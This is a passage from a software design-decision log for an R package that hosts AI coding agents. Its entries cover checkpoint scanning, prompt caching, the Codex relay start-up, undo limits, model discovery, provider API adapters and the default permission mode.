  of the person's edits; the 150-700 entry valley costs at most the budget plus two scans per
  request, not two scans per call (ten-call request at 600 entries: 20 to 3 scans, 4.1-4.7 to
  0.62 s, T6). Past the budget, the person's edit between two calls of the request is recorded by
  its end scan as the turn's change, so undoing the turn reverts it, as in a project over the
  budget before; within it the edit stays theirs.
- Contract-visible: 04 section 3.1 (the checkpoint options row) and section 7.16; 03 section 6.16
  Files; G7 sections 3.5 and 3.7; `?gptr_options`, `?gptr_rewind`; the console notice.
- Tests: ckpt-files "a request spends the scan budget, then scans once at its end (D-360)", "while
  the scan budget lasts, every writing call scans twice (D-360)", "an incomplete scan ends a
  request's per-call scans without a budget notice"; ckpt-rewind "while the scan budget lasts, the
  person's edit between two calls stays theirs (D-360)", "once the scan budget is spent, the
  request's end scan records that edit (D-360)". Evidence: progress/P32.md Task 6.

## D-361 - P32 A request reuses its messages' kept parts; a loop step that advanced is due now (2026-11-16)
- Rule (`request_build()`, `prompt_request_keep()`): each build keeps, in the session's live
  memo, its messages with each one's element sha256 and estimate per ledger component; the next
  build reuses the sha256 of a message `identical()` (bitwise) to the kept one at its position,
  and its estimate when the API family and the estimator are also the same. Each build replaces
  the whole kept list; `prefix_reset()` (rewind, refreeze) clears it. `prompt_request_estimate()`
  reads the kept estimates, so `run_build()`'s estimate after image elision redoes only the
  elided messages.
- Rule (`run_drive()`, `reactor_next_due()`): the run's task returns 0 after a step that changed
  the loop's state, and a task that returned a number is due at that time instead of at the
  5 ms tick; a task that returned TRUE or NULL (one that waits) keeps the tick.
- Rule (`run_build()`, `entry_path()`, review fix): the runtime note's search reads the path's
  context messages (`path_context()`), so a build projects once: the projection keeps their
  operator messages in order and drops only failed turns, which the search skips.
  `entry_path()` matches every parent at once (linear, was quadratic in the transcript).
- Why: every request re-encoded, hashed and estimated every message (0.55 ms per message per
  turn), and each loop step waited 5 ms for the next (about 22 ms of a 135 ms turn).
- Plan text changed: the estimate is keyed on the estimator, not `registry_generation()`, which
  only `gptr_reload()` bumps (an estimator registered mid-session would keep stale estimates);
  the kept list holds the sha256, not the JSON element, which is only the hash's input.
- Bar (review fixes): PERF-9's turn(300) / turn(0) is at most 1.6, not the plan's 1.3. With one
  projection per build and a linear path walk the installed build gives 1.43-1.53 (turn 55 / 80
  ms): each build still projects the whole path, estimates it and checks it for compaction, about
  0.09 ms per message. An incremental projection is left open.
- Contract-visible: none (context, view, `tokens_est` and components equal the uncached build).
- Tests: prompt-cache "a request built from kept parts equals the uncached build (D-361)", "a
  build encodes and estimates only the messages that changed (D-361)", "after a rewind the kept
  parts are no longer than the transcript (D-361)"; agent-run "a run's step that advanced the
  loop is due now; a waiting run ticks at 5 ms", "a build projects the transcript once; its note
  reads what the projection keeps". Evidence: progress/P32.md Task 9 and "Review fixes - loop".

## D-362 - P32 The Codex relay starts with base only (2026-11-16)
- Rule (`pcli_codex_mcp_args()`): Codex starts gptr's stdio relay as `Rscript --vanilla
  --default-packages=base <mcp_relay.R> <mailbox> <seconds>`. The relay calls base functions only
  (`codetools::findGlobals()`), so attaching no other package changes nothing it does; a later
  edit that needs another package calls it as `pkg::f()`.
- Rule (`pcli_codex_hooks()`, review fix): a coaching exec's hook, which Codex runs on
  SessionStart and every PreToolUse, starts the same way (`... --default-packages=base
  <codex_hook.R> <role> <log> <lib>`); besides `jsonlite`, loaded by namespace, it calls base
  functions only. One hook run: 0.48-0.52 to 0.25-0.28 s (median of 10, interleaved, load 63-167),
  the same allow and deny.
- Why: Rscript attached stats, graphics, grDevices, utils, datasets and methods, which the relay
  never uses, once per request on the Codex route: relay spawn to `initialize` answered went from
  0.329 to 0.131 s (median of 10, interleaved, instant responder, load 490).
- Contract-visible: the relay argv in 04 section 8.5, IC-65 and IC-79; 03 section 8.3 (the argv
  and the relay's start-up time).
- Tests: cli-codex "the codex argv starts gptr's stdio relay; the resume form uses -c
  sandbox_mode=" and the exact-argv tests through `codex_relay_args()`; "without httpuv, later and
  openssl a fake codex evaluates R in the live session" (the relay started with base alone answers
  initialize, tools/list and the call); the relay script test starts it the same way; the hook
  tests "a confined exec is ephemeral, read-only, without Codex's own tools, and hooked", "the
  Codex hook writes its start line and lets a run use only gptr's tools" (run with base alone) and
  the Windows argv test. Evidence: progress/P32.md Task 10 and "Review fixes - loop".

## D-363 - P32 Decision battery: condensed T03 inputs, the 13-million-string object in one mode (2026-11-16)
- Rule: `t03_r2` and `t03_r3` are condensed T03-shaped codes (the dead branch that would build
  `raw`, setDTthreads, fread, rm, setorder by reference, fwrite and writeLines into the project),
  not the recorded calls.json inputs, over data-frame tables: no battery row needs data.table.
- Rule: the 1.3e7-string object (104 MB of pointers, default `gptr.protect_size`) runs only in
  manual + `r(level<=2)`, where its level decides; the R6 row's object is built as R6 builds one.
- Rule: rows are perm_check()'s answers, recorded by a wrapper (nothing a row asks about runs),
  with an ask's question reason and `how_to_allow`; the rewind fixture adds the last turn's object
  and file checkpoint records. The file skips on CRAN.
- Why: the benchmark's inputs are not in the repository; each sizing of that object costs
  0.16-0.3 s; `R6::` in a test is an undeclared dependency (R6 is on the never list).
- Contract-visible: none. Tests: perm-battery (4 blocks). Evidence: progress/P32.md Task 1.

## D-364 - P32 gate details the plan leaves open (2026-11-16)
- Rule (PERF-5): the time ratio pairs N / 4 and N tables, both over the 12.5 million string
  budget: 75 and 300 by default, 307 and 1,231 with `--full`. The plan's 300 and 1,231 need the
  1,231-table list, about 6 GB to walk on 5e2992b. The exact cases (the T03 list at 50 tables, 4e6
  strings) are compared with bytes recorded from 5e2992b in `run.R`. Past 10,000 parts (1,231
  tables, not 300) D-247's list sampling reads its samples' strings again to extrapolate, so the
  `--full` ratio was 1.7-2.5 in T2's prototype against the bar of 1.5; that read is D-247's
  arithmetic (dropping it changes bytes under the budget, the `many` case of test-utils-size), so
  it stays and the `--full` bar waits for a run of about 12 GB (review item K3).
- Rule (PERF-7): the ten-call request also runs at 300 entries, and "scan seconds at most the
  budget plus two scans" holds at every size. Under load a 600-entry scan passes the 0.25 s
  budget, 5e2992b switches to per-turn scans for the session, and its valley moves to smaller
  projects. Calls 4-10 at 600 entries are barred at 1.3 times the 0-entry call, as PERF-4 and
  PERF-9 bar their ratios. The plan's "at most 4 scans per ten-call request at 600 entries" and
  "calls 4-10 scan 0 times" print only: under D-360 the count is about the budget over a scan's
  seconds plus two (3 at 0.2 s, T6; 5 at 0.078 s, after review item K5), so it grows as scans get
  faster, and below about 0.042 s a scan calls 4-10 scan too; the seconds row bars both.
- Rule (PERF-9): "messages encoded per build = new messages only" is barred as equal encodings
  for the same ten-call request after about 44 and about 300 messages. The child's home has a
  user settings file (2 s old, so cached), which every setting lookup checks.
- Rule (times, review fixes): a time without a ratio is barred at twice the installed-build value
  of the review-fix run (P32 progress), at least 0.01 s; PERF-4's ratio is each child's own, then
  the median, so a child slowed by load slows both its sizes.
- Contract-visible: none (development benchmark).
- Tests: dev/bench/tests test-perf "the T03 workload passes the checks of T03's request inputs",
  test-common "bench_args() parses --check, --update, --full and --only". Evidence:
  progress/P32.md Task 1.

## D-365 - P32 An epoch, not an empty store; PERF-4; describe; layering (2026-11-16)
- Rule (epoch): where the plan empties the store, a new epoch makes every stored size
  snapshot-only (as main's `previous` reuse) until the gate or a dot walks it. Emptying made the
  next snapshot walk the whole workspace after each `:=`, `setorder()` or write call, where main
  walked nothing; the gate stays as fresh as main's. Write, edit, sh, bg, script and jobs start no
  epoch: they run no code in this R process.
- Rule (PERF-4): "0 walks of an unchanged binding" cannot hold: T03's request 2 calls
  `data.table::setorder()`, so request 3's gate walks the names it overwrites (`raw` and, native,
  7 small objects) once. `a = raw$t[[2]]; set(a, ...)` must count, and no code shows that
  `sample_summary` aliases nothing. run.R bars request 2 at 0 walks and gap(300) / gap(50) at
  most 1.3, and request 3 at 2 walks and twice its recorded gap (1.08 s served, 0.83 s native at
  300 tables): its walk of `raw` puts its ratio at 1.5 served, 1.2 native.
- Rule (describe): `peter(raw, ...)` walks `raw` once in `gptr_describe()` (env-describe.R, a
  not-reader by the plan); its dot facts walk none.

  `sample_summary` aliases nothing.
- Rule (describe): `gptr_describe()`'s core facts read the store (`dsc_leaf_core()`, `fresh =
  TRUE`), where the plan named env-describe.R 152 a not-reader: `peter(raw, ...)` walked `raw`
  once a request to describe it (review fix); now neither its dots nor its description walk it.
  The ggplot, function, formula and model methods size their objects directly: those hold an
  environment, so a stored size would be walked again anyway.
- Rule (layering): utils-size.R (L0) finds `env_snap_leaf()` and `ckpt_predict()` with `ns_fun()`,
  as doc-replay.R finds gptr-tailor.R. ckpt-rewind.R needed no change.
- Contract-visible: none beyond D-357. Tests: as D-357. Evidence: progress/P32.md Task 3.

## D-366 - P32 A scan checks a folder's entries with one call of each check (2026-11-16)
- Rule (design 6): `ckpt_scan_run()` takes each check once for a folder's entries, and once for
  the known paths: links of the parent folders, case-exact absence, link, stat, regular type, path
  class, read access, each on the entries the checks before it pass. `inspect()` then decides per
  entry in main's order. A file is still checked for a link, linked parents and its type
  immediately before it is read.
- Bar: T03's 1,231-entry root (linked inputs) 4.9-6.0x a scan. Trees of regular files gain
  1.6-1.95x, held back by `path_class()`'s per-path cost and by hashing. The code went ahead on
  the T03 tree. Review fix: `path_norm()` resolves existing absolute paths in one
  `normalizePath()` call and `path_class()` gives a path with no empty, "." or ".." part to
  `path_lexical()` no more (results identical); a scan of 1,231 regular files 0.16 -> 0.12 s.
- Counts: one `ckpt_regular()` call per folder plus one per captured file (the check before
  reading). `ckpt_is_link()` calls are a fixed number per folder plus three per captured file.
  The plan's "one call per directory" is read as "no call per entry".
- Rule (vanished entry): a file deleted between a folder's stat call and its type call fails the
  type call for all; each entry is then checked alone, and the one gone is unread, as an entry
  gone before its stat ("a path could not be read"); the scan goes on. Main stopped the scan
  there ("an error stopped it").
- Contract-visible: none (identical results); the plan's floor paragraph carries the new scan
  numbers.
- Tests: ckpt-scan "a scan's rows, captures and reasons equal main's on a tree of every entry
  kind", "a scan checks each folder's entries with one call per check", "an entry or folder
  swapped for a link after its folder's checks is never read", "a file deleted between its
  folder's stat and type checks is unread, the rest kept". Evidence: progress/P32.md Task 7,
  Review fixes - checkpoint.

## D-367 - P32 Live pass: notebook and knitr requests, plain notebook prompts (2026-11-16)
- Rule (epoch): IRkernel and knitr run cells and chunks without R's top-level task callbacks, so
  the history log (env-history.R) never started D-357's epoch there, and a cell's in-place edit
  that keeps address and fingerprint left a stale size. `run_start()` of a run with no outer run
  starts an epoch where `front_end()` is jupyter, quarto or knitr: each request's first gate walks
  what it overwrites, as main did (one walk per object a request; R's prompt and the console keep
  their sizes).
- Rule (colours): `console_colors()` is 1 in a Jupyter kernel. IRkernel sets
  `crayon.enabled = TRUE`, so the approval question reached the notebook's stream text with raw SGR
  codes (as on main); the progress lines were plain already.
- Rule (decision-only): `gateway_guards()` also refuses the prepared record (`stream_chat_model()`
  of `provider_ready()`'s): an Ollama model's type is its server's, known after the route is
  chosen, so `ollama/tev1:0.8b` was refused first for its 2,048-token window at freeze.
- Rule (billing notice): the variables are removed "from the environment the <cli> CLI runs in,
  not from R's".
- Contract-visible: 04 section 3.1 `gptr.protect_size` row (also a request's start in Jupyter or
  knitr; not amended here); `?gptr_options` (that, and the console `:=` example corrected).
- Tests: utils-size "a request in a notebook or a knitted document walks what it overwrites
  (D-367)"; console-jupyter-progress "a notebook's approval prompt is plain where IRkernel enables
  colour"; gptr-gateway "an Ollama model its server reports decision-only is refused as one first
  (IC-74)"; auth-billing-notice (the wording). Evidence: progress/P32.md Live pass fixes - package
  code.

## D-368 - P33 One capture rule, limits after every call, a disk cap, streamed restore (2026-11-17)
- Rule (capture): before a call that runs R code, every object up to `undo.capture_max` and every
  predicted target up to `undo.memory` is held by reference; nothing is written before a call
  (G7 section 3.4 step 3's eager disk image is deleted; 1.0.x `how = "disk"` fragments restore).
- Rule (budget): after every call and at `agent_end`, images older than `undo.turns` are dropped;
  over `undo.memory` the largest is spilled if a spill directory exists and it fits `undo.disk`,
  else the oldest is dropped; over `undo.disk` the oldest spilled image and its file go. A spilled
  row's bytes are its file's size; a restore streams the file.
- Rule (honesty): reasons name the limit; `ckpt_note()` lists objects over `undo.capture_max` for
  unknown targets; `gptr_checkpoints()` counts a changed or removed object as restorable only
  while its image key or file exists.
- Contract-visible: 04 section 3.1 (undo rows), section 7.16 (objects paragraph); 03 section 6.16;
  supersedes G7 sections 3.4 (steps 3 and 6) and 3.7.
- Tests: ckpt-objects, ckpt-rewind, copy-ckpt (the plan's T2, T3 and T5 tests). Evidence:
  progress/P33.md Tasks 2, 3 and 5.

## D-369 - P33 The 3-way rule compares fingerprints, not addresses (2026-11-17)
- Rule: every expectation of the object checkpointer (settle, created rows, restore, spill, undo
  and redo) holds `ckpt_fp()`, the snapshot fingerprint (address included; NA when unbound), so a
  user's in-place edit after the turn (`x[1] = 99` on a value restored from disk or a copy) is a
  conflict kept unless `force = TRUE`, as `?gptr_rewind` said. Rows of another R process keep the
  `post_address` fallback and conflict unless `force = TRUE`; fragments keep `pre_address` and
  `post_address` (04 section 4.6 unchanged).
- Limit: `fingerprint()` samples at most 64 values of an atomic vector, so an edit of an
  unsampled element of a value restored from disk or a copy is not seen.
- Contract-visible: 04 section 7.16 (conflicts); supersedes G7 section 3.6.
- Tests: ckpt-objects, ckpt-rewind (the plan's T4 tests, the `x[37]` limit among them). Evidence:
  progress/P33.md Task 4.

## D-370 - P33 The undo setting replaces the four gptr.undo_* options (2026-11-17)
- Rule: the core setting `undo = list(capture_max = 1e8, memory = 1e9, disk = 2e9, turns = 20L)`;
  `gptr.undo.capture_max`, `gptr.undo.memory`, `gptr.undo.disk` and `gptr.undo.turns` are its
  option layer, as for `subagents`; `ckpt_limits()` reads `setting_get("undo.<field>")`. The
  defaults are 1.0.x's; `disk` caps a session's spilled images in all, where
  `gptr.undo_spill_max` capped one image. `gptr.undo_capture_max`, `gptr.undo_max_bytes`,
  `gptr.undo_spill_max` and `gptr.undo_turns` are removed, not aliased (NEWS 1.1.0).
- Contract-visible: 04 section 3.1 (four `gptr.undo.*` rows), section 11.2 (`undo`);
  `?gptr_options`, `?gptr_rewind`, the configuration vignette, the cheat sheet.
- Tests: gptr-config, utils-options (the plan's T1 tests). Evidence: progress/P33.md Task 1.

## D-371 - CRAN runs the security core of the tests (2026-11-19)
- Rule: with `NOT_CRAN` not `"true"`, `tests/testthat.R` runs 7 files: `aaa-state`, `auth-redact`,
  `auth-secrets`, `perm-gate`, `perm-plan`, `perm-rules` and `zzz`, with D-240's block skips.
  GitHub Actions runs the whole suite on Windows, macOS and Linux, as before.
- Why: CRAN's incoming pretest archived the 1.1.0 resubmission for "Overall checktime 11 min >
  10 min" on Windows R-devel (code checks 282 s, tests 191 s). CI-93's trim had left about 30 s of
  the 600 s budget, and win-builder's check of the same package took 414 to 648 s. The 7 files took
  4.3 s of the 38 files' 22.5 s in a local CRAN-mode run against the installed tarball (81% less),
  so the Windows tests fall by about 150 s.
- Amends: D-240 and CI-93 (the 35- then 38-file list). Contract-visible: none; `cran-comments.md`.
- Tests: the whole suite unchanged under `NOT_CRAN=true`. Evidence: the pretest log
  (incoming_pretest/gptr_1.1.0_20261119_044917), the local timing table and win-builder's check time
  in progress/P33.md.

## D-372 - P34 gptr Agent is hosted and released in gptr (2026-11-26)
- Rule: the bridge lives in the top-level `gptragent/` folder, outside the R package
  (`.Rbuildignore`, conventions section 3); its id `gptragent`, Python package and asset name
  `gptragent.brxt` are unchanged. Its version is `DESCRIPTION`'s Version and its manifest
  repository `https://github.com/Broccolito/gptr`, because Biorouter's updater compares the tag of
  that repository's latest release with the installed `manifest.version`. A published gptr
  release `vX.Y.Z` (never a prerelease or draft) gets `gptragent.brxt`, `gptragent-X.Y.Z.brxt` and
  `SHA256SUMS` from `.github/workflows/gptragent.yaml`, which refuses a tag other than `v` + both
  versions. Broccolito/GptrAgent is archived with no final release (maintainer, 2026-11-26).
- Contract-visible: none in the R package; Biorouter's card and catalog move to Broccolito/gptr.
- Tests: gptragent/tests/test_bundle.py `test_the_bridge_is_released_with_gptr`. Evidence:
  progress/P34.md Task 1.

## D-373 - P34 An outside agent's served R calls are recorded (2026-11-26)
- Rule: an `r` or `inspect` call served with no live run that ran (status ok, or stopped part-way
  with expressions done), was not refused and is not in plan mode appends the run path's
  `gptr.mcp_r` entry to the served session (for `gptr_mcp_serve()`, its dedicated session,
  `gptr_last()`); inside a run the old rule stands. `inspect` is history, not code, unless it
  changed objects (IC-48). With no run and a `gptr_doc()` binding the call goes out on P14's
  `console:direct` channel, so the bound .R, .Rmd or .qmd gets a direct R line that
  `gptr_export()` keeps; a call stopped part-way sends `n_done` and records what ran.
- Contract-visible: 04 §6.3 `gptr_mcp_serve()` recording rule, with §11.5's direct R line
  (R130-15); `console:direct` gains an optional `n_done`; `?gptr_mcp_serve`.
- Tests: test-mcp-recording.R "plan and non-recording runs record no code, failed R what ran,
  idle R its session" and "idle served R records on the server's session and its bound document
  (D-373)". Evidence: progress/P34.md Task 2.

## D-374 - P34 gptragent/ is the gptr plugin for Claude Code and Codex (2026-11-26)
- Rule: `gptragent/.claude-plugin/plugin.json` and `gptragent/.codex-plugin/plugin.json` declare
  the plugin `gptr` with one inline MCP server `gptr`; root marketplaces
  `.claude-plugin/marketplace.json` and `.agents/plugins/marketplace.json` (both named `gptr`)
  list `./gptragent`. Claude Code runs `uv run --no-project --python ">=3.11" --directory
  ${CLAUDE_PLUGIN_ROOT}/src python -m gptragent`; Codex expands no variable in a plugin's MCP
  config, so it runs the same command with `cwd = "./src"`, `tool_timeout_sec = 300`,
  `startup_timeout_sec = 60` and `env_vars` forwarding the discovery variables. The bridge's
  texts name no host. `scripts/version.py` moves the plugin versions and `build_brxt.py` refuses a
  mismatch; the `.brxt` allowlist is unchanged.
- Contract-visible: none in the R package.
- Tests: gptragent/tests/test_plugins.py; test_bundle.py (plugin versions); test_bridge.py (no
  host named). Evidence: progress/P34.md Task 3.

## D-380 - P35 The compact_calls setting, on by default (2026-11-26)
- Rule: the core flag setting `compact_calls`, default `TRUE`; `gptr.compact_calls` is its option
  layer, and it is changed with `gptr_config(compact_calls = FALSE, .scope = )` as any setting.
  The console reads it with `setting_get("compact_calls", session)` where it renders a call
  (`console_tool_line()`) and once per evaluation (`eval_open()`). No other option or command.
- Contract-visible: 04 section 11.2 (`compact_calls` row); `?gptr_config`, the configuration
  vignette, the cheat sheet.
- Tests: gptr-config (the names, default, validation, layers and print). Evidence: progress/P35.md
  Task 2.

## D-381 - P35 A compact call is one row; printed output shows 5 rows a call (2026-11-26)
- Rule: with `compact_calls`, a call that would expand to code rows (more than one line, or one
  that does not fit) is its head and its first non-blank line, cut before a dim `(+N more lines)`
  counting the other non-blank lines (D-187); other calls are unchanged. An edit's result is always
  `edited <path> · +a -r`. The printed output of `r` code (output, messages and warnings) shows at
  most 5 rows a call, then one dim `    (+N more lines)` after the call; the model's result is
  unchanged. With `FALSE` every row is as before (D-207, D-245).
- Contract-visible: 04 IC-82 (tool calls, printed output).
- Tests: console-render (compact rows of r, write, edit, MCP, codex_shell and an error; FALSE;
  the output cap). Evidence: progress/P35.md Task 2.

## D-382 - P35 An approval prints the code of a call drawn compact (2026-11-26)
- Rule: `last_call` is `c(<session id>, <call id>, "compact")` for a call drawn compact, and
  `ui_call_shown()` returns `"full"`, `"compact"` or `""`. Under a compact call the ask prints its
  code rows (`console_code_rows(..., 20L, width)`, the block the full call line draws), then the
  question; the `?` view leaves out code that fits 20 rows and shows a longer call's code, at most
  40 rows, as after a full call block (D-243). A call the console did not draw keeps its one row.
- Contract-visible: 04 IC-77 (the approval's call line), IC-82.
- Tests: console-ui (an approval of a compact call; its ? view). Evidence: progress/P35.md Task 2.

## D-383 - P35 /calls [n] shows the last calls in full (2026-11-26)
- Rule: `/calls [n]` (default 1, a positive whole number) prints the last `n` `tool_call` blocks of
  the session's messages (`msg_calls()` over `s$messages`), oldest first, whole: the full call rows
  with every code row (`console_tool_line(compact = FALSE, n = Inf)`), then a path tool's change
  rows as its approval shows them (`ui_request_change()`: an edit's old and new text, a write's
  content), uncut, at the live rows' column (the command's margin is taken off); `No tool call
  yet.` before one. A sub-agent's calls and a CLI route's own steps (Codex's shell) are not
  listed. Amended by the 1.3.0 live check (2026-11-27, RStudio): the calls a CLI route makes to
  gptr's tools are no messages of the session either, so `mcp_serve_call()` keeps them in the
  session's live state (`served_calls`) and `/calls` lists them after the messages' calls. Amended by the P35 review (2026-11-26): whole calls, the live column, `n`
  only digits.
- Contract-visible: 03 section 6.17 (the command list); the interactive-console vignette, `?peter`,
  the cheat sheet.
- Tests: console-commands (`/calls`, `/calls 2`, before a call, a bad `n`, `/help`). Evidence:
  progress/P35.md Task 3.

## D-390 - P36 A CLI route's models come from its CLI (2026-11-26)
- Rule: `pcli_discover()`, the `discover()` of `claude-cli` and `codex`, asks the CLI through
  `pcli_talk()` (15 s, 4 MB of output, process tree killed, stderr dropped, the reactor runs), with
  no prompt and no tokens: Claude Code `-p` in stream-json with the user's settings loaded (for
  `applied.model`; their SessionStart hooks run) and `--tools ""`, `--disable-slash-commands`
  (claude 2.1.323 reports the same models and settings without them) sends `initialize` and
  `get_settings`; `codex app-server` gets `initialize`, `initialized`,
  `model/list` (every page, at most 20) and `config/read`, else `codex debug models` (models not
  hidden). Ids and effort levels are kept as reported (Claude `resolvedModel`, else `value`; Codex
  `model`); no name is filtered. Rows enter the catalog's discovered layer (`catalog_inventory()`).
- Rule: gptr asks once per R session and CLI version: an answer, or a failure, is kept in memory
  per CLI command (`pcli_cache_key()`: path and file time, which an update changes); a run's
  `agent_start` (after the version probe) and `/model` ask when nothing is kept for that
  command, `gptr_models(provider = , refresh = TRUE)` asks again. `pcli_models()` and the P20 lists go;
  each built-in route declares only `default`.
- Contract-visible: 04 section 7.20, 03 section 8.4 (not amended here); `?gptr_models`,
  `?gptr_egress`, the language-models article.
- Tests: test-cli-discovery (11 blocks; fixtures/cli/ probe recordings); test-console-commands
  "/model on a CLI route lists the models its CLI reports and names the default"; test-live-cli
  (shapes only). Evidence: progress/P36.md Task 1 and Review fixes.

## D-391 - P36 A route's default is the model the user's CLI starts with (2026-11-26)
- Rule: `default` runs the model the CLI reports, passed as `--model` or `-m`, since gptr's runs
  keep `--setting-sources ""` and `--ignore-user-config`: Claude `get_settings` `applied.model`,
  else initialize's default row; Codex `config/read` `model`, else the `isDefault` row. Unknown:
  no model flag, the CLI chooses, no notice. Supersedes D-097 item 1 (the fixed list and the
  `gpt-6-sol` fallback).
- Rule: `pcli_default_model()` names it in `/model`, `/status`, the status line and the `default`
  row of `gptr_models()` (`default (<id>)`). First-run setup saves `<cli>/default` without a probe,
  which would ask the egress question during setup.
- Contract-visible: 04 section 7.20, 03 section 8.4 (`codex/default`), not amended here; `?peter`.
- Tests: test-cli-discovery "a route's default runs as the CLI's own: its reported model, else no
  model flag"; test-console-commands "/model and /status name the model a CLI's default runs
  (#44)". Evidence: progress/P36.md Task 1.

## D-392 - P36 Any model id may be written in, for every route and provider (2026-11-26)
- Rule: `model_resolve()` of `<known provider>/<id>` the catalog lacks returns the id as typed,
  with one notice per reference (`gptr_message_model_write_in`, naming the provider's listing when
  it has one): tool calls only on a remote chat or CLI route (never a local server, IC-74, or a
  classifier), text input, thinking `off`, unknown limits and price, `locality = "unknown"`. An
  unknown provider or an empty id stays `unknown_model`. Resolution is an exact (or
  separator-normalised) id, a declared alias, a provider named alone, else this write-in; a name
  alone that is none of these is `unknown_model` with suggestions (`model_near()`, then edit
  distance), never a similar model by family or substring. A CLI route's notice comes once, from
  `pcli_write_in()` when the run is built, saying when discovery had no list to check against.
- Rule: Codex execs carry `config/read`'s `model_provider` with its `model_providers.<id>` table
  (inline TOML), `openai_base_url` and `model_catalog_json` as `-c` overrides; of the table only
  Codex's documented keys without a credential or command go (`pcli_codex_provider_keys`), and
  the rest (`experimental_bearer_token`, `http_headers`, `query_params`, `auth`, `gateway_oauth`,
  unknown keys) is named in one notice. Claude routers through `ANTHROPIC_BASE_URL` stay removed
  by the `cli-claude` billing guard.
- Contract-visible: 04 section 7.5 (`model_resolve()` row), section 4.9 (`local`), section 2.2
  (the message class), not amended here; `?gptr_models`, `?gptr_provider`.
- Tests: test-catalog-models "an id the catalog lacks is written in once, with conservative
  capabilities (D-392)", "a name that is no catalog id or alias never resolves to a similar model
  (D-392)"; test-cli-discovery "a model id the CLI does not list is passed as written,
  with one notice (D-392)", "Codex runs keep the user's model provider through -c, never its
  credentials". Evidence: progress/P36.md Task 2 and Review fixes.

## D-393 - P36 gptr matches no model name: catalog data decides (2026-11-26)
- Rule (data): `catalog_seed()`, `catalog_overrides()`, the alias and dated-suffix regexes,
  `provider_default_models()` and the shipped preset globs go. `dev/release/catalog-reviewed.json`
  (each entry with its source) holds `overrides`, `aliases` (a models.dev family, or a `ref`) and
  per-route `defaults` (`model`, `small`, `system1`); the snapshot carries it, a refresh keeps it.
  An alias is the newest non-deprecated model of its family (a tie: the shortest id);
  `model_default()` and a provider named alone take `defaults`, then a detected CLI; settings win.
  The `extended` preset applies where `cache_min` exceeds the projected standard prefix.
- Rule (record): `thinking_effort` (TRUE, FALSE, NA), `thinking_budget` (NULL or `list(min, max)`),
  `temperature` (TRUE, FALSE, NA) and `owner`, filled by models.dev and by native listings
  (`provider_models()`, Ollama `/api/show`); `capabilities` loses `adaptive_thinking` and `effort`.
  Adapters read only these: a budget where `thinking_budget` is set and `thinking_effort` is not
  TRUE (`adp_budget_thinking()`), else named levels; bedrock-converse thinking for owner
  "anthropic". The Google version helpers, Bedrock's `anthropic\.claude` test, OpenRouter's id
  prefixes and `adp_level_effort()` go.
- Exception: `catalog_ollama_cloud()`, the Ollama `:cloud` and `-cloud` tag check (P05), stays.
  It is a fail-closed privacy guard, not a model choice: IC-74 (07 sections 2 and 2.1) makes
  local-only inference reject cloud selectors before any state is sent, and the tag is the one
  signal before discovery, or when a listing has no `remote_host` or `remote_model`.
- Contract-visible: 04 sections 4.9, 7.5 (`preset_tools()`), 11.10, 03 section 8.4, IC-73, IC-80,
  not amended here; `?gptr_models`, `?gptr_config`, `?gptr_provider`, NEWS 1.3.0.
- Tests: test-catalog-models "aliases follow the catalog's family data, never model names
  (D-393)"; test-prompt-sections; test-provider-registry (native listings); the provider adapter
  files. Evidence: progress/P36.md Tasks 3 and 4.

## D-394 - P36 The shipped snapshot is built from models.dev at release time (2026-11-26)
- Rule: `dev/release/catalog-snapshot.R` builds `inst/extdata/models.json.gz` from models.dev
  `api.json` and its decision list with gptr's converter (version 3; older caches are ignored),
  keeps gptr's providers, adds the reviewed data and stops when an alias or default names no
  model; an entry gptr cannot convert is skipped (respan/span-01, context 0, failed the whole
  conversion). Release: review `catalog-reviewed.json` against the providers' official lists, then
  run it. `dev/catalog/build_models.R` is deleted; the snapshot test keeps its 200 KB ceiling.
- 2026-11-26: 704 models, 23.6 KB gzipped, source "models.dev (MIT)". Reviewed: claude-mythos-5-2
  added; the GPT-6 healthcare variants get their own family; Sonnet 5.5 cache read 0.10. Left to
  write-in: claude-mythos-5-1, claude-mythos-5, gpt-6-cyber, gpt-6-rosalind, chat-latest and two
  Groq previews. Conflicts kept for lack of a confirmed source: in progress/P36.md Task 3.
- Contract-visible: 04 section 11.10 (not amended here); supersedes the 2026-10-03 seed.
- Tests: test-catalog-models "the shipped snapshot is models.dev with gptr's reviewed data (D-393,
  D-394)". Evidence: progress/P36.md Task 3.

## D-395 - P36 Provider adapters follow the current APIs (2026-11-26)
- Rule: Anthropic sends `anthropic-version: 2026-10-21` and never temperature, top_p or top_k (the
  version's only break gptr hits); a budget model gets `enabled` with `budget_tokens`, others
  `adaptive` with `output_config.effort`; `off` is `disabled` only where the levels list it, and a
  forced `tool_choice` is allowed with thinking disabled.
- Rule: `adp_temperature()` sends a temperature only where `temperature` is TRUE (NA is no), to a
  reasoning model only with thinking `off`. Gemini: `thinkingBudget` (`off` 0, unset -1) for a
  budget model, else `thinkingLevel` as listed (`off` the lowest listed); function-call ids always;
  tool-result images in `functionResponse.parts` on level models (amends D-035 item 3).
- Rule: xAI, DeepSeek, Ollama and vLLM get `reasoning_effort` by name, `none` only where `off` is
  listed; OpenRouter gets `reasoning.max_tokens` for a budget model, else `reasoning.effort`,
  never `none` when reasoning is mandatory, and `cache_control` only where prices bill cache
  writes. The `supports_reasoning_effort` compat field is removed (a user's value is ignored).
- Contract-visible: IC-80 (owner, temperature), 04 section 4.9, not amended here; NEWS 1.3.0.
- Tests: test-provider-anthropic "off is `disabled` where the levels list it, else no thinking
  field (D-395)"; test-provider-openai-responses, test-provider-openai-completions,
  test-provider-google, test-provider-bedrock. Evidence: progress/P36.md Task 4.

## D-396 - 1.3.0 The default permission mode is auto (2026-11-26)
- Rule: the `mode` setting's default is `"auto"` (the maintainer's request); the permission gate is
  unchanged, so auto keeps every question and refusal it had: level-4 and control actions, reads
  of registered secrets and secret-to-network flows ask; a computed `system()` command and the
  evaluator guard's calls (`q()`, `readline()`) are refused; deny and ask rules apply. Readers
  take the setting's own default: `setting_get("mode")` loses its `default = "manual"` (the
  settings service is builtin:gateway's, which no filter removes), and `context_provide_mode()`,
  `/mode` and `/status` without a session read the setting. A served session without `mode`, a
  non-interactive run, sub-agents, rebuilt and replayed sessions and the codex route's sandbox
  (workspace-write in auto, IC-65) follow the setting as before. An untrusted project's mode still
  only tightens (IC-52), now from auto: without a stricter user setting every mode a project may
  save applies there, and `gptr_config(mode = )` in it no longer warns (`settings_untrusted_warn()`
  compares with the default). Kept: `agent_mode()` reads Claude Code's `permissionMode: default`
  as `manual` (that name asks on first use; it is no gptr default), and `pcli_params()` gives a
  direct adapter call without a mode `manual` (the strictest mapping).
